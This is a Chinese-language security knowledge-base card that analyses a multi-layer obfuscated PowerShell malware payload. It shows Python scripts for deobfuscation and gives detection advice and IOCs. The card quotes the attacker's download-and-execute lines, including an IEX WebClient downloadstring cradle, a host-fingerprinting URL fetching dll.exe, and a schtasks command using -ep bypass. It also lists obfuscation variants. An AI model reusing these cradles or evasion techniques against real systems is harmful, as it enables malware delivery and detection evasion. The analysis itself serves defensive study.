---
id: code-analysis-reverse-obfuscation-powershell-envsubstr-index-reorder-deflate-reverse
title: PowerShell 云端载荷三层去混淆：$Env:COMSpEc[4,15,25] 子串拼出 iex，-f 索引乱序重排 + Base64 DeflateStream + 反转全文
type: scenario
domain: code-analysis
path: code-analysis/reverse/obfuscation
technique: powershell-envsubstr-format-index-deflate-text-reverse-deobfuscation
tags:
- powershell
- obfuscation
- deobfuscation
- malware-analysis
- deflate
- base64
- iex
- windows
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T15:11:16+08:00'
  notes: 已对照原文全文核对并用脚本验算：-f 的 64 段字符串按乱序索引数组重排确实得到 Invoke-Expression {1}(New-Object IO.StreamReader ...ReadToEnd(); 再 -f [CHaR]39,[CHaR]36（39=单引号、36=$）；FromBase64String 的 1852 字符 base64 经 raw deflate 解压得 2609 字符反转文本，反转并按 K4M→"、ujd→\、Ppw→$、UwP→|、504→' 及 + 拼接清理后对应原文 246-285 行的主机指纹/下载脚本；$Env:COMSpEc[4,15,25]=iex（COMSPEC 下标）与原文一致；已修正原文「从不出现 Invoke-Expression 字面量」及「seT-VaRIablE 实为 $av 反转」两处错误表述，并补全反转后的清理步骤（同步改 staging 草稿）。原文无受影响版本与 CVE；IOC 与原文一致。
url: /docs/code-analysis/reverse/obfuscation/code-analysis-reverse-obfuscation-powershell-envsubstr-index-reorder-deflate-reverse/
draft: false
kb_aliases:
- $Env:COMSpEc 子串拼 iex
- 环境变量字符下标构造命令名
- -f 索引数组乱序重排
- DeflateStream 载荷全文反转
- PowerShell 云端脚本去混淆
- gzinflate base64_decode 云端载荷
---

## 一句话结论

云端下发的 PowerShell 脚本经过多层混淆：先 `gzinflate(base64_decode(...))` 解出第一层；第一层用 `.( $Env:COMSpEc[4,15,25]-jOIn'')( ... )` 从环境变量 `COMSPEC` 的字符串下标 4/15/25 取出 `i e x` 拼成 `iex`（全文无字面 `iex`），参数是一串用 `-f` 按打乱索引重排的 64 段字符串再 `-f [CHaR]39,[CHaR]36` 把 `{0}/{1}` 换成 `'`/`$` 得到 `Invoke-Expression (New-Object IO.StreamReader (New-Object IO.Compression.DeflateStream (New-Object IO.MemoryStream (,([Convert]::FromBase64String('<b64>')))), [IO.Compression.CompressionMode]::Decompress)), [Text.Encoding]::ASCII)).ReadToEnd()`；这段 Base64 → Deflate 的文本还被整段反转（反转后按脚本自带的替换链 `K4M`→`"`、`Ppw`→`$`、`UwP`→`|`、`504`→`'` 等清理），才还原出明文主机信息收集/下载脚本。

## 原理

- **外层（PHP 描述）**：云端返回的脚本经 `gzinflate(base64_decode(...))`，即 base64 再 zlib/deflate 压缩，解开后才是 PowerShell 文本。
- **环境变量字符下标拼命令**：`$Env:COMSpEc` 是环境变量 `COMSPEC`（`C:\Windows\system32\cmd.exe`，PowerShell 环境变量不分大小写），`[4,15,25]` 恰好是 `i`、`e`、`x` 三个字符，`-join ''` 后得到 `iex`；再 `.( ... )` 调用。脚本里从不出现 `iex` 命令的字面量（`Invoke-Expression` 只作为后续 `-f` 片段里的字符串数据出现），命令名只靠下标取值拼出。
- **`-f` 索引乱序重排**：主字符串写成 `"{4}{28}{19}{23}...{33}"`，后面跟 64 个单引号片段数组，用 `-f` 按占位索引取值拼回；片段顺序被故意打乱（占位符是 0..63 的乱序排列），静态读时看似乱码。文章里给出的小工具就是拿索引数组 `a=['4','28','19',...]` 依次 `s[int(i)]` 拼回。
- **字符码替换占位**：拼回的串里再 `-f [CHaR]39,[CHaR]36`——39 是单引号 `'`，36 是 `$`，把 `{0}`、`{1}` 换成引号和美元符，于是模板成为可执行的 `Invoke-Expression (New-Object IO.StreamReader (New-Object IO.Compression.DeflateStream (New-Object IO.MemoryStream (,([Convert]::FromBase64String('...')))), [IO.Compression.CompressionMode]::Decompress)), [Text.Encoding]::ASCII)).ReadToEnd()`。
- **Base64 + DeflateStream**：内层 `Base64 → DeflateStream → ASCII` 读出文本；这段文本又是**整段倒序**（如开头 `seT-VaRIablE 3oVYAr` 是 `Set-Variable`/变量名的倒序与大小写混写，倒序片段 `hctac` 即 `catch`），要反转回来才能读——同时也是普通静态字符串扫描看不到关键字的原因。
- **反转后的内容**：变量 `$av/$avs/$mac` 收集 MAC（`getmac /FO CSV`）、`root\SecurityCenter2` 的 `AntiVirusProduct` 杀软名单、360 的 `zhudongfangyu` 服务是否存在（是则追加 `ZDFY`）、`Win32_OperatingSystem` 的版本/位数、`win32_computersystem` 域名、`$env:USERNAME`，拼进 `http://172.104.73.9/dll.exe?3&mac=...&av=...&ver=...&bit=...&flag2=...&domain=...&user=...` 下载执行；并按 `Ddriver` 服务状态和 `%TEMP%\pp.log` 是否存在，分新旧主机走 `new.json`/`old.json`、`IEX`（见关联卡描述）。

## 触发条件

- 分析者掌握云端拉回来的 PowerShell 文本（如计划任务 `powershell -e <base64>` 解出的下载语句：`IEX (New-Object Net.WebClient).downloadstring('http://v.beahh.com/v'+$env:USERDOMAIN)`）；
- 该文本已被 `gzinflate(base64_decode)` 解出第一层；
- 无解密密钥依赖（全是对称字符串变换），离线即可还原。

## 利用步骤

1. 拿到云端原文（`http://v.beahh.com/v`），先按 PHP 的 `gzinflate(base64_decode(...))` 解出第一层 PowerShell。
2. 认 `$Env:COMSpEc[4,15,25]-jOIn''` → 下标 4/15/25 取 `iex`（任何环境变量字符串下标取字符的写法同理）。
3. 把 `-f` 后面的 64 段单引号片段切成数组（`split("','")`），按前面 `{N}` 占位索引（乱序数组 `a`）逐个 `result += s[int(i)]` 拼回；把拼回的模板里 `{0}` 换成 `'`、`{1}` 换成 `$`。
4. 取出模板 `FromBase64String('...')` 里的 Base64 串 → 解出字节 → `DeflateStream` 解压 → ASCII 文本。
5. 文本是倒序的：整段 `[::-1]`（或 PowerShell 的 `-join` 逆序写法）反转，再按脚本自带的替换链（`K4M`→`"`、`ujd`→`\`、`Ppw`→`$`、`UwP`→`|`、`504`→`'` 并拼合 `'+'` 字符串片段）清理，得到明文脚本（变量表、`getmac`、`AntiVirusProduct`、URL 等）。

## PoC

```python
# 第 3 步：把 -f 的 64 段单引号片段拼成一行 s 后按索引数组拼回（原文脚本）
s = """'JUpnV+WdSzp2k+','fYruj1+8On39Ff2ieKsA1nmzVgFcFtkCc8Sz3dTE1iti1d9/796yuKIJolc', ... ,'TSGC2aPMLYCC82uE44StBTr+id8Jv'"""
s = s.split("','")
a = ['4','28','19','23','15','46','38','27','56','47','10','62','35','29','59','16','60','0','34','55','37','13','57','52','6','50','18','61','2','36','43','45','53','22','26','31','51','1','49','21','20','54','14','7','5','40','17','58','25','30','3','39','42','24','63','11','44','8','41','32','48','12','9','33']
result = ""
for i in a:
    result += s[int(i)]
print(result)
# 结果: Invoke-Expression (New-Object IO.StreamReader (New-Object IO.Compression.DeflateStream (New-Object IO.MemoryStream (,([Convert]::FromBase64String('...')))), [IO.Compression.CompressionMode]::Decompress)), [Text.Encoding]::ASCII)).ReadToEnd()
```

```python
# 第 4-5 步：Base64 -> raw deflate -> ASCII -> 反转
import base64, zlib
raw = zlib.decompress(base64.b64decode(b64), -15)   # DeflateStream 是 raw deflate
print(raw.decode('ascii')[::-1])
```

```powershell
# 拼 iex 的原理（下标 4/15/25 得 i/e/x）
$Env:COMSPEC[4,15,25] -join ''   # -> iex
```

## 变体与关联

- 关联：[[code-analysis-reverse-obfuscation-powershell-braced-variable-format-reorder]]（`${...}` 花括号变量 + `-f` 重排的同类）、[[code-analysis-reverse-obfuscation-powershell-encodedcommand-gzip-xor35-shellcode]]、[[code-analysis-reverse-obfuscation-powershell-bytearray-xor-iex-multistage]]、[[code-analysis-reverse-obfuscation-powershell-string-insert-replace-webclient-assembly-load]]、[[code-analysis-reverse-obfuscation-powershell-integer-array-scriptblock]]、[[code-analysis-reverse-obfuscation-vbs-chr-junk-powershell-selfread-gzip-reverse-appdomain-load]]。
- 变体：环境变量子串可换成从 `$env:PATH`、`$PSHOME` 或任意常量字符串取下标；`-f [CHaR]39/36` 可换成 `-replace` 或 `[string][char]39`；DeflateStream 可换 gzip/`IO.Compression.GZipStream`；反转可换成 `-join` 逆序（如 `(-join $x[...])`）或逐字符 `[char][int]` 码表。
- 检测要点：PowerShell Script Block Logging（4104）中 `FromBase64String` + `IO.Compression.DeflateStream` + `Invoke-Expression` 组合；`$Env:COMSPEC[...]` 这类以环境变量下标取字符的表达式；`-f` 后跟大数组且占位符乱序的写法；`schtasks /tr "powershell -ep bypass -e <base64>"` 的 base64 解码可看到 `IEX (New-Object Net.WebClient).downloadstring(...)`。

## 检测与防御

- 启用 PowerShell Script Block Logging / Module Logging，并对 4104 内容做规则：`DeflateStream`、`FromBase64String`、`Invoke-Expression`、`downloadstring` 同时出现判为可疑；
- 禁止或限制 `powershell -e/-EncodedCommand`（本链的计划任务即以 `-ep bypass -e` 运行）并监控 `schtasks /create /ru system`；
- EDR 监控 `$env:COMSPEC` 下标索引取值、`-f [CHaR]` 拼串等混淆特征；也可直接用脚本块日志把已还原文本再跑一遍字符串匹配；
- 对 `v.beahh.com`、`w.beahh.com`、`172.104.73.9` 等已知 IOC 做 DNS/网络封禁。
